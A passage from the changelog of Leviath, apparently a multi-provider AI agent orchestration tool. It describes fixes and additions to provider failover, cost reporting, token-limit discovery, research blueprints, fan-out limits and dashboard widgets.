  turned on and none of them were. An OpenAI-shaped stream reports no usage
  unless asked, and OpenRouter never asked - so a streamed run there would have
  priced itself at zero, on the one provider whose usage carries the price the
  account was actually charged rather than an estimate. The chunk that carries
  that price was also the one arm that dropped it. And a streamed tool call had
  nowhere to carry the `thought_signature` Gemini 3.x issues and then demands
  back, so the next turn would have been refused.

- Fixed: a failed model call says what went wrong. `FailureKind` shipped in
  0.5.1 and never reached the one call that matters: every provider's `infer`
  and `infer_stream` goes through a single send, and that send threw the typed
  error away and kept only `Display` on it - the same sentence whether the
  hostname did not resolve, the port refused, the certificate was not trusted or
  the request timed out. So a run parked by a network problem told its owner
  only that something had failed, and the extra patience a provider earns for
  being slow rather than dead could never be reached: three timeouts still
  pulled a working provider out of service for every run on the box. The label
  is attached where the typed error still exists, on the send, on the body read
  and on a stream that stops mid-answer.

- Fixed: a network problem at a stage boundary parks the run instead of killing
  it. The same failure one call earlier, on the stage's own inference, paused
  the run for a `lev resume`; landing it on the "which stage next" call ended
  the run and threw away every stage it had finished. Which of the two happened
  was decided by nothing but what was in flight when the network went. Both
  lanes now read the failure the same way and say the same thing about it, and a
  run parked mid-choice keeps its pending choice, so a resume asks where to go
  next rather than re-running the stage that already answered.

- Fixed: a call that sat out the whole 15-minute job deadline parks the run,
  like every other way of running out of time. It was the one that did not:
  a provider-side timeout failed over and then parked, while the outer backstop
  - which only fires when things are *worse* - failed the run outright.

- Fixed: counting a prompt's tokens or listing a provider's models no longer
  inherits the 15-minute inference deadline. Neither generates anything, so the
  answer either arrives promptly or is not coming, and both callers already cope
  without one. The token count is the one that hurt: it runs before the request
  is sent and outside the deadline that bounds the call itself, so a provider
  that accepted the connection and answered nothing froze the run there for
  fifteen minutes with nothing in flight to show for it. They get thirty seconds.

## 0.5.1 - 2026-08-26

- Changed: `lev ps`, the TUI and the HTTP API describe a run's time the same
  way. There are three spans and they answer different questions - AGE (how long
  since it was launched), WORK (how much of that it spent working) and MOVED (how
  long since it last got anywhere) - and each surface used to show a different
  subset of them under names that did not match. `lev ps`'s `AGE` column was in
  fact MOVED, which the `--all` block already called `LAST MOVED`; the TUI showed
  neither; the HTTP API served raw stamps and left the arithmetic to the client.
  Now the live and offline `lev ps` tables both head all three, the TUI header
  reads `12m3s work · 1h old`, and every run object from `GET /api/runs`,
  `GET /api/agents`, `GET /api/agents/{id}`, `GET /api/agents/{id}/children` and
  `lev ps --json` carries `age_secs` and `working_secs` computed alongside the raw
  stamps. One formatter and one set of accessors back all of them.

  If you parse the `lev ps` table, the column you want is now headed `MOVED`;
  `lev ps --json` is the stable place to read it from.

- Fixed: a run's duration counts only the time it was working. The dashboard
  timed a run from `started_at` against the wall clock, so a run left paused, or
  sitting on a question nobody had answered, went on climbing while nothing was
  happening on its behalf - and the timer the dashboard did keep was rebuilt
  from transitions it had watched, so a pause that began before it opened, or
  while it was closed, was counted as work. The daemon now keeps the clock
  itself and records it on `meta.json` (and per stage on `stages.json`) as
  `active`, so every reader gets the same figure. It runs while the run is
  inferring, calling tools, or held for its own fan-out workers and sub-agents,
  and stops for paused, blocked on a person, parked until the machine is fixed,
  and finished. It survives a pause, a resume and a daemon restart, and a
  restart does not bill the run for the outage. Runs written by an older build
  have no clock and still report their wall-clock span.

- Changed: a provider that answers slowly keeps its place in the rotation four
  times longer than one that cannot be reached at all, so the default pulls it
  after twelve consecutive failures rather than three. Both were counted the
  same, and they do not mean the same thing: nothing listening on the port is a
  fact about the provider, while a timeout is usually a fact about one request -
  a large prompt against a busy server. Three of those in a row is an ordinary
  afternoon on a big run, and pulling a working provider there took it away from
  every other run for the full five-minute cooldown. Twelve rather than never,
  because a provider that accepts connections and answers nothing is still one
  no run should be sent to. `provider_failures_before_open` sets both, so `0`
  still disables the breaker outright.

- Added: a failed provider call says what actually went wrong. Every transport
  failure used to arrive as one string, and `Display` on a `reqwest` error says
  the same sentence whether the hostname did not resolve, the port refused, the
  certificate was not trusted, or the request timed out - so "could not reach the
  provider" covered four different problems with four different remedies. The
  kind is now worked out where the typed error still exists, carried in the
  message so it survives every layer that only passes strings, and logged as a
  `failure_kind` field. A refusal is placed by the socket error underneath it
  rather than by its wording, so Windows, macOS and Linux all name it the same
  thing. HTTP statuses are split too: a 404 (usually a `base_url` path or a model
  that is not there) reads differently from a 400, and both differently from a
  5xx.
- Added: a Rhai provider can supply `failure_kind` alongside `kind` when it
  throws. `kind` says how the runtime should treat the failure; `failure_kind`
  says what it was. A name this build does not know is ignored rather than
  refused, so a script written against a later version still runs.

- Fixed: `lev update` removes the `serves = []` that older builds wrote into
  every `[model_providers.*]` block. The line never meant anything - `serves` is
  the fallback list a script provider with no `list_models` uses, and an empty
  one is the same as no entry - but it reads as a declaration that the provider
  serves nothing, which is exactly what a provider whose `list_models` was never
  asked looks like from outside. So it took the blame for a routing failure it
  had no part in.
- Changed: `serves` distinguishes "not mentioned" from "mentioned as empty".
  They were one empty `Vec`, which is what made the stale line unremovable: a
  save-back writes whatever the field holds, and an empty `Vec` writes as
  `serves = []` however it got there.

- Added: providers are asked to get a run's models ready before it starts, through
  a new `Provider::warm_models` that defaults to doing nothing. Ollama implements
  it, because it is the one provider where "ready" is a state the machine has to
  be put into: it serves a model out of memory and can only report the window it
  truly allocated for one it has resident. A run whose first inference loads the
  model had already sized its context regions against a guess from the model's
  name by then, and percentage budgets resolve once, at spawn, into absolute
  numbers - so that guess was not corrected later, it was what the whole run used.
  Measured on a developer machine: 7.9 seconds for a cold 32B-class model and 0.2
  seconds for one already resident, so the cost is paid once rather than per run.
  Script providers can implement `warm_models(state, models)` too.
- Fixed: a bare `--model` override put pairs in the fallback list that nobody
  asked for and nothing serves. The override replaces the model on every entry
  while leaving each entry's provider alone, so `--model gpt-5.5` against a stage
  listing `{provider = "anthropic", ...}` produced `anthropic/gpt-5.5`, which sat
  there until a failover reached it and moved the run onto a route that cannot
  answer. A renamed pair is now dropped when some provider serves that model and
  this one does not. Only on a definite no: a provider that claims nothing cannot
  tell us the pair is wrong, and treating silence as rejection would throw away
  every route to it.
- Fixed: a script provider with a `[model_providers.<name>]` block was only
  asked what it serves when it happened to be the machine's `default_provider`.
  Every other one claimed no models however good its `list_models`, so no
  blueprint could route to it without pinning it by name - and switching the
  default was enough to break a provider that had worked the day before.
  Priming now reaches every configured script provider. Still not every `.rhai`
  on disk: compiling the lot is the cost the registry exists to avoid, but a
  provider somebody wrote a config block for is not "a script on disk".
- Added: a run says which Rhai scripts it needed and could not use.
  `flags.broken_scripts` on `meta.json` and the API, `complete (broken script)`
  in `lev ps`, and a `⚠ N broken scripts` badge in `lev dash`. A broken output
  validator is skipped rather than fatal - reading a script bug as "the answer
  is wrong" would burn the retry budget on it - so the run completed, reported
  success, and the only trace was a line in the daemon log. An answer nobody
  checked looked exactly like an answer that passed.
- Added: `lev validate` compiles the machine's global script tools and script
  providers, not just the blueprint's own `tools/`. Nothing checked them until a
  run needed one, and by then a broken provider reads as "the agent cannot find
  a model" rather than "this file does not compile".
- Changed: `lev update` does not offer to run a package manager when it knows
  this copy is already the newest on its channel. It still updates bundled
  blueprints and applies config migrations, which is what somebody who installed
  the binary their own way came for - and what they previously had to decline an
  upgrade prompt to reach. A check that could not run still offers the upgrade:
  not knowing is not the same as being current.

- Added: `decode_base64` for Rhai scripts, and `encode_base64` for tool scripts,
  which had neither. The provider engine has offered `encode_base64` for some
  time with no way to read a value back, and the tool engine offered no base64
  at all - so a tool fetching a JSON API that returns a base64 field could not
  open it, and a provider script could write one it could not read.
  `decode_base64` fails rather than returning something wrong, and says which of
  the two failures happened: input that is not valid base64, and input that is
  valid base64 but decodes to bytes that are not UTF-8. The second is not a typo
  on the caller's part - base64 carries any bytes and a Rhai string holds text -
  so the two need different fixes and the message says so.
- Changed: both engines now call one implementation, the way they already share
  `encode_uri`. Two functions reachable by the same name from two engines is a
  difference nobody finds until a script works in one and not the other.

- Fixed: `GET /api/models` published a guess for every provider whose real
  answer is a network call away. It built a registry and listed straight away,
  never priming, so the token limits it reported came from a table matched
  against each model's name. Measured against a running server: Ollama reported
  131,072 for a model its own server serves at 262,144, and all 418 OpenRouter
  models carried compiled figures despite that provider having fetched the real
  ones for some time. The route now primes first, with a five second budget, and
  a provider that does not answer in time keeps its table and says so.
- Added: Google reports its own token limits to the runtime. The native
  `/v1beta/models` listing has always read `inputTokenLimit` and
  `outputTokenLimit` and handed them to the model picker, while `capabilities()`
  - which is what percentage region budgets resolve against - answered from
  family defaults matched off the model's name. The authoritative numbers were
  being fetched and thrown away.
- Added: Ollama asks `/api/ps` before `/api/show`. That endpoint reports the
  window the runner actually allocated for a loaded model, which is the only
  figure that is an observation rather than an inference: `num_ctx` is what a
  Modelfile asked for, and the architecture length in `model_info` is what the
  weights allow rather than what the server will serve. A model nothing has
  called yet still falls back to `num_ctx`.
- Added: `limits_source` on every `GET /api/models` entry - `api`, `builtin` or
  `override` - so a client can tell a limit the provider reported from one this
  build matched off a model's name. They look identical once printed and are not
  worth the same: a window that is wrong by a factor of two makes every
  percentage region in the run wrong by the same factor, and nothing downstream
  can tell. Anthropic and OpenAI report `builtin` and always will: neither
  `/models` endpoint carries token limits at all.

- Fixed: the research blueprints crossed to the right index and then asked it
  the wrong question. Told to reach past category listings, a survey searched an
  awards guide - exactly the kind a category filter cannot reach - and appended
  three entries it already had to the query, which turns "what is on this list"
  into "confirm these are on this list". The entry it was missing sits third in
  the results for the same search without those three names, on that guide's own
  page for it. The survey stages now say not to name what you already have in an
  index query. This is the failure that survives crossing indexes properly,
  because the query still looks like the right one.

## 0.5.0 - 2026-08-24

- Fixed: naming a script provider as `default_provider` did not send any stage
  to it. A blueprint entry that names a model and no provider is resolved by
  asking the configured providers which of them serves it, and script providers
  were not among those asked - they are compiled the first time they are used
  rather than enumerated. So a machine with a local model serving exactly what
  the blueprint asked for sent every stage somewhere else, and setting
  `default_provider` changed nothing. The provider named as the default is now
  asked too, which is one script compiled rather than every script on disk. It
  answers from its own `list_models`, or from a new
  `[model_providers.<name>] serves` list for a script that has none. Per-stage
  models are unaffected: this decides the route, so a tiered blueprint keeps
  each stage on the model its author picked.
- Added: `GET /api/update` reports `latest`, `update_available` and `checked_at`
  alongside the install method and command, so a console can tell whether an
  update is worth mentioning instead of inferring it. It was comparing the
  daemon's version against a number baked into the site at deploy time, which
  only knows the stable channel and is as stale as the last build - so a daemon
  on `alpha` or `beta` was unjudgeable, and the people most likely to want an
  update prompt were the ones who could not have one. All three are `null`
  together when the check has not run, could not reach the network, or had no
  channel to ask about, which is the "cannot tell" a client already renders.
- Added: `lev update` says whether the version you have is the newest on your
  channel, from the same lookup the API uses and through the same
  `plan_json`, so the terminal and the console cannot disagree about the same
  binary. The route answers from the daemon's cached result and never waits on
  a network call: asking on every page load costs nothing and at most starts a
  lookup for whoever asks next. `update_check = false` in the config turns the
  lookup off for an install that should make no outbound request nobody asked
  for; the routes still answer, reporting `null` for whether anything newer
  exists. On by default, through a named serde default rather than a bare
  `#[serde(default)]`, which for a bool would have silently switched it off for
  every config written before the key existed.

- Fixed: a turn in which the model only wrote to its own context left no trace
  in the stage log. Those calls are resolved by the dispatcher rather than the
  tool lane, and the lane is where `[tool]` lines are written, so a batch made
  entirely of them went straight past the only place that records what ran -
  while still counting towards the run's tool-call total. A run could report
  tool calls beside a log holding none of them, which reads as a lost log
  rather than as an agent that spent its turn taking notes.
- Added: `GET /api/update` reports how this copy of Leviath was installed and
  the command that upgrades it, as the same JSON `lev update --check --json`
  prints. The browser console had no way to ask, so it printed one hard-coded
  `brew upgrade` at everyone, including the Windows users it could never work
  for. Read-only, available without `--allow-admin`, and announced as the
  `update.plan` capability.
- Fixed: a run could be named with the model's scratch instead of a title. The
  check that was meant to catch this was a length check, on the reasoning that
  reasoning is longer than a title, so anything short got through: a chat
  template's stop token (`<|end_of|`), the model reading the instruction back
  ("drafting a short title (max 8 words, no quotes)"), and a model stuck
  repeating itself ("response. response. response.") were all stored and shown
  to people as the names of their runs. A title is now cut at the first control
  token, and refused if it loops or paraphrases the instruction. A refused
  reply leaves the run with no title, which is already how it falls back to
  showing the task, and the reason is recorded on the run.
- Fixed: `lev serve` announced itself before it had the port. A machine where
  something else already held 3000 saw `Leviath API server listening on
  http://127.0.0.1:3000` and then a bare `os error 48`, which reads as a server
  that started and crashed rather than one that never started. It binds first
  now, and a taken port says so and names `--port`. The startup line reports the
  address the socket actually got, so `--port 0` prints the port the system
  chose instead of `:0`.
- Fixed: the accumulating regions in the bundled blueprints are sized by their
  percentage alone again. An absolute `max_tokens` had been added alongside the
  percentage to stop a `30%` region resolving to 300,000 tokens on a 1M-token
  model, but a ceiling low enough to do that binds on every model above the
  window it was picked for, so from 200K upward the cap decided the size and the
  percentage decided nothing. A region that resolves to the same number on a
  200K model and a 1M one is not percentage-sized. The size was not the fault:
  280,000 tokens re-sent at 4% cached is expensive and the same 280,000 mostly
  cached is not, and the `volatility` declaration is what changed that.
- Changed: the test behind those regions asserts the `volatility` declaration
  and no longer requires an absolute ceiling, and is keyed on the region's kind
  rather than on how large its percentage looks. It previously examined only
  regions at 20% or more, which stopped covering anything the moment those
  percentages moved - it reported that through its vacuity check rather than
  passing on an empty set.

- Fixed: `deep-researcher` carried the same ceiling just lifted from
  `researcher` - its report is written from `claims`, and `claims` was a 40-item
  sliding window, so a run above a fan-out of up to twelve workers could deliver
  forty findings however much they handed back. Every worker's findings funnel
  through those slots, which makes it the level where the ceiling cost most.
- Fixed: the research blueprints told the model to find "the authoritative index
  for the domain" and stopped there, so a run settled its whole candidate list
  from one index without ever learning what that index leaves out. Every index
  has an inclusion rule, and the rule is invisible from inside: a category
  listing looks like a list of everything, because the things it excludes are
  the ones it does not mention. On a measured run every candidate came from
  category listings, and a well-regarded subject filed under a different
  category was never a candidate at all - it appeared twice in 32M tokens, both
  times as page furniture. The survey stages now require crossing two
  structurally different kinds of index and asking what would have to be true of
  something for it to appear in neither.
- Changed: `wide-researcher`'s overview no longer asks the model to "write
  concisely". Density is worth asking for and brevity is not: the entries a
  shorter draft drops first are the unfamiliar ones that take a sentence more to
  explain, which are also the ones the reader could not have found alone. It now
  asks for coverage, and for the long tail to arrive with what makes it
  different.

- Fixed: `wide-researcher`'s adversarial pass told the model to go through
  `claims`, `contradictions` and `analysis` - three regions that belong to
  `deep-researcher`, which is where the stage had been copied from. Nothing
  failed: the stage ran, found nothing to attack because it was looking for
  regions that were not there, and passed the report through unchallenged. It
  now reads the regions this blueprint actually has, and a test asserts over
  every bundled blueprint that a stage prompt never names a region its own
  blueprint does not declare.
- Fixed: the `deep_dive` stage wrote nothing. On a measured run it spent 77
  seconds, made no tool call, and left its `deep_dives` region empty, while
  `compare` next door - which gates its edge on having written `comparisons` -
  filled its region every pass. The edge out of `deep_dive` is now gated the
  same way, so a focused read that records nothing cannot be mistaken for one
  that never happened.
- Fixed: a research report is written from the `claims` region, and `claims` was
  a 30-item sliding window, so claim 31 evicted claim 1 and no run could deliver
  more than 30 findings however much it read. Measured: an agent that consumed
  8.8M tokens and cost $35 handed back 2,596 bytes, fewer than one that consumed
  462K and cost $2.41, because both filled the same 30 slots. The window is now
  wide enough that the token budget is what bounds it.
- Changed: the researcher's summarize stage no longer asks for a "concise"
  report. Concision is right for a report a person reads and wrong for one
  another agent reads, and this blueprint is both - as a fan-out worker its
  report IS the hand-off, so anything left out is deleted from the run. Length
  now follows the material.
- Added: `deep_dive` and `challenge` state in their transition prompts that
  going back to `survey` is available and when to take it. Both already had that
  edge and neither used it; an edge a transition prompt does not mention is one
  the model does not weigh.
- Fixed: a per-model inference pool configured under the model's own name did
  nothing when the resolver reached that model through a gateway. The same model
  carries a different id per route - `claude-sonnet-5` direct,
  `anthropic/claude-sonnet-5` through OpenRouter - and the table matched exactly,
  so the operator had to know which spelling the resolver would land on and got
  no warning when they guessed the other one; the pool silently stayed at the
  global default. A bare name now covers every route to that model. A full
  gateway id stays specific to the route it names and wins for that route when
  both are written, and Ollama size tags keep their own pools, so a 70b never
  inherits a 9b's limit.
- Fixed: the bundled blueprints left their bulk `temporary` regions - the ones
  tool results accumulate in - without a `volatility`, so each defaulted to
  `rewritten`: assumed to change entirely every turn, and therefore never cached.
  Measured on a research run, a 280,000-token findings region cached at 4%,
  meaning the same content was re-sent, re-billed and re-processed on every
  inference for the rest of the stage. They now declare `grows`, so the settled
  part caches and only the newest is sent.
- Fixed: those same regions had a percentage budget and no ceiling. A percentage
  is written against the window the author had in mind, and the window is not a
  constant: `30%` was 60,000 tokens against a 200K-token model and 300,000
  against a 1M-token one, with nothing in the blueprint changed. Each now carries
  a `max_tokens` cap as well. A test asserts both properties over every
  discovered blueprint rather than a list of known ones, so the next bulk region
  somebody adds is covered too.

- Added: `cost_usd` and `subtree_cost_usd` on the agent tree routes, so what a
  run cost is one request rather than a walk. A sub-agent's cost is on the
  sub-agent's own record, and skipping that walk understates a fan-out badly:
  one run's own record said $10.76 against a subtree of $190.91. A subtree total
  is `null` when anything under it could not be priced, with
  `subtree_unpriced_calls` saying how much is missing. Announced as `runs.cost`.
- Added: `leviath.cost.total`, an OpenTelemetry counter of spend in USD by
  provider and model, carrying the same figure the run record does. A call
  nothing can price contributes nothing rather than a zero.

- Added: `[limits] max_agents_per_run` caps how many agents one run may
  create, sub-agents included. A run's price is very nearly its headcount:
  measured across four finished research runs, cost per agent stayed between
  $5.37 and $9.05 while the count ranged from 10 to 42. `max_child_depth`
  bounded the depth and a fan-out stage's `max_items` bounded one split, but
  nothing bounded the total. A run at its ceiling stops widening and finishes
  on what it has; it is not failed. `0`, the default, is no ceiling.
- Fixed: a `fan_out` tool call ignored the item ceiling its own blueprint
  declares. `max_items` lives on a `mode = "fan_out"` stage and the tool is
  called from ordinary stages, so a tool-driven split created as many workers
  as the model named. Measured on a blueprint declaring `max_items = 3`:
  splits through that door made five and six, and one run reached 34
  sub-agents where an earlier one reached 7. A blueprint that declares no
  ceiling still has none.

- Fixed: `lev validate` and the daemon disagreed about which model a stage
  runs. The daemon asks every provider for its model list before anything runs;
  validate did not, so a gateway with an unprimed catalogue answered from the
  compiled-in table and validate named a different model from the one the run
  would use. It primes too now, on a short timeout.
- Added: `lev validate` says when a stage cannot run the model it leads with,
  naming what it runs instead, and says when a stage has no fallback left. A
  later entry nothing serves is not reported: every bundled blueprint ends with
  Ollama so a machine running one can use it, and listing that as unserved would
  read as a fault list and bury the line that matters.
- Fixed: the no-reachable-provider lint fired on every blueprint that names
  models without pinning routes, reporting `(tried , )` and telling the reader
  their stage would fall back to a default model. An entry that pins no provider
  is a question for the resolver, which has a registry; the lint does not.

- Fixed: a provider claimed models belonging to other vendors. `serves_model` decided from the capability table, reading "differs from the
  default capabilities" as "the table knows this model" - but a provider whose
  fallback for an unknown model is a family-shaped guess differs from the
  default for every string, so it claimed everything. Measured: `google`
  claimed `claude-opus-5`, and since this is what decides where a bare model
  name resolves, a stage could have run on a provider that cannot serve it.
  Each vendor now recognises its own models by name.
- Changed: `deep-researcher` and `wide-researcher` drop the `voice` stage and
  ask for Claude Opus at the stage that writes the report. Measured on one
  report polished by seven models, a single Gemini pass grades 11.7 with no
  stock phrasing, and adding the voice pass on top gives 11.9: the second pass
  cost a stage and moved nothing. At the writing stage Opus cited 44% of the
  sources it had against GPT-5.5's 16% of more than twice as many, and the
  earlier run only got Opus there by accident, through the substitution bug
  that is now fixed.

- Fixed: a fan-out worker's bibliography vanished when the parent's
  `sources_index` was near its budget. The merge built one block of every source
  the worker found and handed it to a whole-entry write that refuses anything
  over budget, discarding the refusal. Measured on a finished 7-worker run: the
  region ended at 19,461 tokens of 20,000 holding **four** worker bibliographies,
  and the other three were nowhere, with nothing reporting it. The merge now
  contributes what fits and warns, naming the worker and how many sources were
  dropped, so a report that cannot cite a source at least says why.

- Fixed: a Rhai script provider ignored the rates written for its models.
  Every built-in provider answers from `[model_capabilities]` first; the script
  provider held the same overrides, used them for capabilities, and never asked
  them for a price, so every call on a script model reported unpriced however the
  rate was configured. That is the one case where the operator's own number is
  the only price there will ever be, since a self-hosted endpoint publishes none.

- Fixed: `lev resume` on a cancelled run did the work and reported failure.
  Paging a stopped run back in restores it ready to work, so nothing paused is
  left to un-pause and every check said no, while the run was already going
  again. Caught by running it rather than by a test: the run advanced from
  iteration 4 to 5 and the command still exited 1.

- Added: `[limits] notify_spend_usd = [5, 25, 100]` emits an event the first
  time a run's spend passes each figure, naming the running total and the stage
  that was running when it crossed. A run that quietly spent $274 looked, from
  outside, exactly like one making ordinary progress; this is what says so while
  it is still going. Reporting only: it does not stop a run, since stopping one
  mid-stage throws away work and is a different decision. A run holding calls
  that could not be priced says its figure is not exact rather than reporting a
  confident number that is wrong (#573).

- Fixed: a cancelled run can be resumed. Cancelling stops a run rather than
  ending it, and everything needed to carry on is already written down: the
  journal in `run.lvr`, every region in `context.json`, the stage and iteration
  in `meta.json`, and any parked fan-out in `fanout.json`. A status check was
  treating `Cancelled` like `Complete`, so `lev resume` could not reach it.
  Startup recovery still leaves cancelled runs alone: somebody stopped that run
  on purpose, and restarting the daemon is not them changing their mind (#576).

- Fixed: the researcher agents stopped writing the regions their own later
  stages read from. Measured over two finished runs, `claims`, `contradictions`
  and `analysis` held nothing across all 225 snapshots of one, and
  `comparisons` held 2% of its budget across 251 snapshots of the other, while
  the accumulator regions sat at 83-99%. `challenge` was attacking empty
  regions and `synthesize` was building the report without the claims it is
  told to build from. The instruction lived only in `system_prompt`; it is now
  named in `transition_prompt`, where the decision is actually made, and the
  edge out of the stage is gated on the region having changed.

- Fixed: `read_file` on a directory told the model to call `list_dir`, which 21
  of the bundled agents' stages do not grant. It now answers with the directory's
  contents, so the model can pick its next path in one call whatever the stage
  allows. Long listings are capped and say how many entries they left out.

- Fixed: a stage asking for a model got whichever model the matching route
  happened to name. Entries were matched as a whole `provider/model` pair, so
  `deep-researcher`'s `polish` stage, which lists `gemini-3.1-pro-preview`
  first, ran `claude-sonnet-5`, and `synthesize`, which lists `gpt-5.5` first,
  ran `claude-opus-5`. Resolution now groups by model, so the blueprint's
  preference order is the order that is tried (#578).
- Changed: a blueprint names models, not routes. `models = ["gpt-5.5",
  "claude-sonnet-5"]` asks each configured provider which of them serves the
  model, the user's default provider first, so the same blueprint runs on
  whichever provider a machine actually has. A table still pins a route where
  only one exists: `{ provider = "ollama", model = "qwen3.5:9b" }`. The old
  `{ provider = ..., model = ... }` form is still read. Every bundled agent has
  been rewritten this way, which drops one entry per route: they listed the same
  model up to five times to be reachable from any provider.
- Fixed: a model no configured provider serves is skipped with a warning naming
  it, and the stage falls through to the next model listed.
- Fixed: the blueprint editor and The Lair showed a stage's models as one local
  model. They read only entries carrying both a provider and a model, so a
  blueprint that leaves routing open lost every entry but the pinned one.
- Fixed: a run died with `Function call is missing a thought_signature in
  functionCall parts` on reaching a Gemini stage. Nothing dropped the signature:
  the calls were made by a different model. A blueprint that runs one stage on
  grok and the next on Gemini carries the conversation across, and Gemini
  rejects function calls it never signed. Calls it cannot have signed are now
  folded into the assistant's text, which keeps what the run learned without
  replaying a call the model will refuse.
- Changed: `deep-researcher` and `wide-researcher` no longer carry the research
  transcript into `polish`. That stage rewrites the report named in
  `report_path` and never needed the turn-by-turn history, which was prompt
  weight on the most expensive model in the run.

- Added: every bundled provider can price a call. OpenRouter learns rates from
  the same `/models` fetch that teaches it context windows; Anthropic, OpenAI and
  Google get a table transcribed from their pricing pages, stamped with the date
  it was read because those vendors serve no prices through their APIs; Ollama
  reports a known zero for local inference; Claude Code reports nothing, since it
  bills a subscription rather than per token. A per-model config entry overrides
  any of it and is the only place a negotiated rate can live. `lev models show`
  prints the rates, the date, and the warning.
- Changed: `deep-researcher`, `wide-researcher` and `researcher` ship the
  measured configuration. Two new stages: `challenge`, a different vendor
  attacking the analysis on the only path to the report, and `polish`, a
  plain-language rewrite that changes no fact, number, citation or caveat. Each
  stage's model is the one that measured best for its job. Sub-researchers can
  now split their own work when a slice turns out to be several independent
  subjects.

- Fixed: a stage running on Gemini could not be followed by a stage on
  Anthropic. Gemini attaches a `thought_signature` to its tool calls, history is
  replayed to whichever provider runs next, and Anthropic rejects the unknown
  key outright. The field is no longer serialized; the providers that want it
  (the OpenAI-shaped path, Gemini included) already attach it deliberately.
- Fixed: a fan-out worker's bibliography now reaches its parent. The merge took
  a worker's findings and dropped its sources, so `sources_index` described only
  what the parent read itself - 33 entries at the root of a run whose tree held
  419. Merged entries are deduplicated by URL and carry the worker they came
  from instead of a citation number, because `[n]` is per agent and renumbering
  would repoint the citations already in the merged findings.

- Fixed: `TokenUsage` meant two different things depending on the provider, so
  any arithmetic over it was wrong for one of them. Anthropic reports
  `input_tokens` exclusive of both cache counts; the OpenAI shape reports a
  `prompt_tokens` that includes `prompt_tokens_details.cached_tokens`. Cached
  tokens were billed twice on one side, and `total_tokens` omitted cache reads
  and writes entirely on the other. Every provider now normalises to one
  contract: `prompt_tokens` is fresh input, the three input counts are disjoint,
  and `total_tokens` covers all of them.
- Added: a run reports what it cost. The provider's own figure is used when it
  gives one (OpenRouter now asks for it, and a script provider can report
  `cost_usd`); otherwise the model's rates via the new `Provider::pricing()`.
  A run with any call that could not be priced reports its cost as unknown
  rather than as a partial total, and says whether the figure is the provider's
  or computed. Per-call cost lands in the journal, run totals in `meta.json`.

- Added: a looping stage is now told what its previous visit actually added,
  measured, so it can judge whether another pass is worth running. A stage that
  loops sees the same accumulated context on every entry and cannot tell a
  productive pass from a barren one; the counters that existed
  (`max_revisits`, the `stuck` thresholds) end a stage on how many passes have
  run rather than on whether the last one produced anything, cutting off the
  useful pass and the wasted one alike. Progress is growth in the regions a
  blueprint already marks `volatility = "grows"`, so nothing needs new
  configuration. The note goes to a `progress_report` region when one is
  declared, else `conversation`.

- Added: catalog entries for `x-ai/grok-4.6` and `meta/muse-spark-1.2`. An
  uncatalogued model inherits an 8192 max-output ceiling, so a stage asked to
  rewrite a whole report truncated at 8192 on every attempt and never finished
  one. OpenRouter reports no completion ceiling for either, so the table is the
  only place the real limit can come from.
- Fixed: a `fan_out` tool call no longer kills the run when its workers finish.
  The fan-out parks its caller and delivers the workers' report as that call's
  tool result, but the rest of the batch landed with a placeholder result for
  the fan-out call already in it, so the report arrived as a second
  `tool_result` under the same id and the next request came back
  `400 each tool_use must have a single result`. Live runs died with their
  workers already spawned and their findings collected. The call now keeps its
  `tool_use` block in the assistant turn and gets exactly one result, the real
  one. Only the tool entry point was affected; a `fan_out` stage was always
  fine, which is why this survived so long.

- Added: `GET /api/runs` takes a `parent` filter. A run's sub-agents are runs,
  so a console that draws workers nested under the run that started them was
  paging by a unit it does not display: a page of fifty could be seven visible
  rows and forty-three workers hanging off them, and on a fleet that fans out
  ten ways one visible row per page is possible. `parent=none` lists only the
  runs nobody started, which is what a top-level list wants; `parent=<run_id>`
  lists that run's direct children, which is the paged, sorted, searchable form
  of `GET /api/agents/{id}/children`. Omitting it lists every run exactly as
  before. `total` then counts what was asked for rather than every run on the
  machine, which is what makes it worth printing beside a list. Announced as
  `runs.parent`; cursors minted before this existed stay valid.
- Fixed: the API guide explains every capability the server announces. `GET
  /api/config` hands a client a list of strings and expects it to change what it
  does based on them, and twenty-three of the thirty-six had never been written
  down anywhere but the source, so the only way to learn what one meant was to
  read the daemon. There is now a table of all of them, and a test that fails
  when a capability is announced without being explained, because announcing and
  documenting are one act or they drift.

- Fixed: the dashboard's Context tree keeps its columns lined up whatever the
  regions are called. The name sat in a fixed sixteen-character column that
  padded a short name but never cut a long one, so `stage_instructions` - which
  is eighteen characters, and is in the layout every bundled agent uses - ran
  straight into the kind beside it and pushed that row's token bar two cells
  right of every other row's. The column now sizes itself to the longest name
  in the snapshot, within bounds, with a name past the bound cut rather than
  costing every other row the width its bar needs. Both columns keep a gap
  open, since a cell filled edge to edge reads as one word.

- Fixed: a temperature reached the wire as `0.699999988079071` rather than
  `0.7`. `InferenceRequest.temperature` is an `f32` and `serde_json` stores one
  by widening it to `f64`, so every request carried the widened value. It read
  as a Leviath bug in provider error text, and Z.AI refuses it outright - "The
  temperature parameter is illegal", at most two decimal places - which made the
  whole GLM family unusable: `z-ai/glm-5.3` failed at iteration 0 on every run.
  An `f32` now serializes through its own `Display`, which gives the shortest
  decimal that round-trips, so `0.7` stays `0.7` and an author who wrote `0.125`
  keeps it. All four providers that send a temperature.
- Fixed: a model that takes only its default temperature no longer kills the
  run. `gpt-5.5` rejects any other value outright, the capability table said it
  supports one because the rest of the `gpt-5` family does, and a research run
  died at `analyze` after 37 iterations and 2.4M tokens over an HTTP 400. The
  table is corrected, but a table is the wrong thing to depend on - the next
  model to behave this way will be wrong in it on the day it ships - so the
  refusal is now read from the API's own error, the request retried without the
  field, and the answer remembered for the rest of the process. Both the direct
  OpenAI provider and the OpenRouter gateway, which reaches the same models.
- Fixed: text in the dashboard's long-form boxes wraps instead of running off
  the edge. The task editor on the new-run screen, the response box, and a
  stage's system and transition prompts all sat on a textarea left in its
  default no-wrap mode, which scrolls sideways; with the cursor at the end of
  a long task, the beginning of what you had just written was off screen. They
  now wrap at word boundaries and split a word too wide to fit, so a pasted URL
  stays readable too.
- Added: those same boxes are one component with markdown formatting. Bold,
  italic, strikethrough, underline, inline code, a code fence, links, headings,
  bullet and numbered lists, and quotes, each with a keyboard chord and a
  button on a toolbar along the top of the box. Every button's face is drawn in
  the style it applies (the bold one is bold, the struck one is struck), it
  lifts under the pointer, and the box's bottom border names whatever the
  pointer is over and its chord. A chord wraps the selection when there is one
  (`shift` + arrows selects) and opens an empty pair at the cursor when there is
  not; the list, heading and quote keys toggle, and apply to every line a
  selection touches. Chords read `⌘B` on macOS and `ctrl-b` elsewhere, and both
  modifiers are accepted everywhere, because most terminals never forward
